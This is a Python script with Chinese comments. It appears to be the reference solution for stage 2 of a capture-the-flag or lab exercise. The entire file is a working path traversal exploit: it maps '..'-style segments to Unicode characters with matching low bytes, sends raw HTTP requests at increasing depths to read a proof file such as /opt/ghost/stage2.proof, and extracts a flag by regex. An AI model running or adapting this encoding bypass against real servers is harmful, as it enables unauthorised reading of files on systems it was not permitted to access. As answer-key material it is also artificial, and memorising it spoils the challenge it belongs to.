#!/usr/bin/env python3
"""Stage 2 参考实现：原始路径请求并读取 stage2 proof。

脚本会按深度范围逐级尝试，并对 proof 路径同时尝试原样和末字符
百分号编码两种写法；实际 proof 位置以侦察结果为准。
"""

from __future__ import annotations

import argparse
import json
import re
import socket
import sys
from urllib.parse import urlsplit


def _low_byte_char(code: int) -> str:
    for cp in range(0x4E00, 0x9FFF + 1):
        if (cp & 0xFF) == code:
            return chr(cp)
    raise ValueError(f"找不到低字节为 0x{code:02x} 的字符")


def to_low_byte_chars(target: str) -> bytes:
    """把 ASCII 路径片段转成低 8 位等价的 UTF-8 字节串。

    每个目标字符替换为一个同低字节的 Unicode 字符，再整体 UTF-8 编码，
    这样请求行里是原始 UTF-8 字节，而不是百分号编码。
    """
    return "".join(_low_byte_char(ord(ch) & 0xFF) for ch in target).encode("utf-8")


def proof_variants(proof_path: str) -> list[bytes]:
    """proof 路径的两种写法：原样，以及末字符百分号编码。"""
    raw = proof_path.encode("utf-8")
    encoded = proof_path[:-1].encode("utf-8") + f"%{ord(proof_path[-1]):02x}".encode("ascii")
    return [raw] if encoded == raw else [raw, encoded]


def send_raw(host: str, port: int, path: bytes, timeout: float = 15.0) -> bytes:
    host_header = host if port in (80, 443) else f"{host}:{port}"
    request = (
        b"GET " + path + b" HTTP/1.1\r\n"
        + b"Host: " + host_header.encode("ascii") + b"\r\n"
        + b"Connection: close\r\n\r\n"
    )
    with socket.create_connection((host, port), timeout=timeout) as sock:
        sock.sendall(request)
        chunks = []
        while True:
            chunk = sock.recv(4096)
            if not chunk:
                break
            chunks.append(chunk)
    return b"".join(chunks)


def main() -> int:
    parser = argparse.ArgumentParser(description="Stage 2 参考实现：原始路径请求")
    parser.add_argument("--base", default="http://127.0.0.1:48080", help="目标根地址")
    parser.add_argument("--target-segment", default=".%u002e", help="需要低字节映射的路径片段")
    parser.add_argument("--proof-path", default="/opt/ghost/stage2.proof", help="stage2 proof 路径")
    parser.add_argument("--depth-start", type=int, default=3, help="上跳深度起点")
    parser.add_argument("--depth-end", type=int, default=10, help="上跳深度终点")
    parser.add_argument("--dry-run", action="store_true", help="只打印路径结构，不发送")
    args = parser.parse_args()

    parts = urlsplit(args.base)
    host = parts.hostname
    if not host:
        print(json.dumps({"stage": 2, "ok": False, "error": "base 缺少主机名"}, ensure_ascii=False))
        return 2
    port = parts.port or (443 if parts.scheme == "https" else 80)

    segment = to_low_byte_chars(args.target_segment)

    if args.dry_run:
        sample = b"/stage2/" + (segment + b"/") * args.depth_start + proof_variants(args.proof_path)[0]
        print(json.dumps({
            "stage": 2,
            "dry_run": True,
            "segment_utf8_hex": segment.hex(),
            "segment_utf8_repr": repr(segment),
            "depth_start": args.depth_start,
            "depth_end": args.depth_end,
            "sample_path_repr": repr(sample),
            "sample_path_text": sample.decode("utf-8", "replace"),
        }, ensure_ascii=False, indent=2))
        return 0

    if args.depth_end < args.depth_start:
        print(json.dumps({"stage": 2, "ok": False, "error": "depth-end 小于 depth-start"}, ensure_ascii=False))
        return 2

    last_error = ""
    last_preview = ""
    for depth in range(args.depth_start, args.depth_end + 1):
        for variant in proof_variants(args.proof_path):
            path = b"/stage2/" + (segment + b"/") * depth + variant
            try:
                raw = send_raw(host, port, path)
            except Exception as exc:  # noqa: BLE001
                last_error = str(exc)
                break

            text = raw.decode("utf-8", "replace")
            last_preview = text[:800]
            match = re.search(r"[A-Za-z0-9_]+_stage_2\{[^}\r\n]+\}", text)
            if match:
                print(json.dumps({
                    "stage": 2,
                    "ok": True,
                    "depth": depth,
                    "proof": match.group(0),
                    "path_repr": repr(path),
                    "response_preview": text[:1200],
                }, ensure_ascii=False, indent=2))
                return 0
        if last_error:
            break

    print(json.dumps({
        "stage": 2,
        "ok": False,
        "error": last_error or "所有深度均未找到 stage2 proof",
        "tried_depth": [args.depth_start, args.depth_end],
        "last_response_preview": last_preview,
        "hint": "确认 stage1 已完成；检查 proof 路径；可扩大深度范围或改用其他 proof 路径候选",
    }, ensure_ascii=False, indent=2))
    return 1


if __name__ == "__main__":
    sys.exit(main())
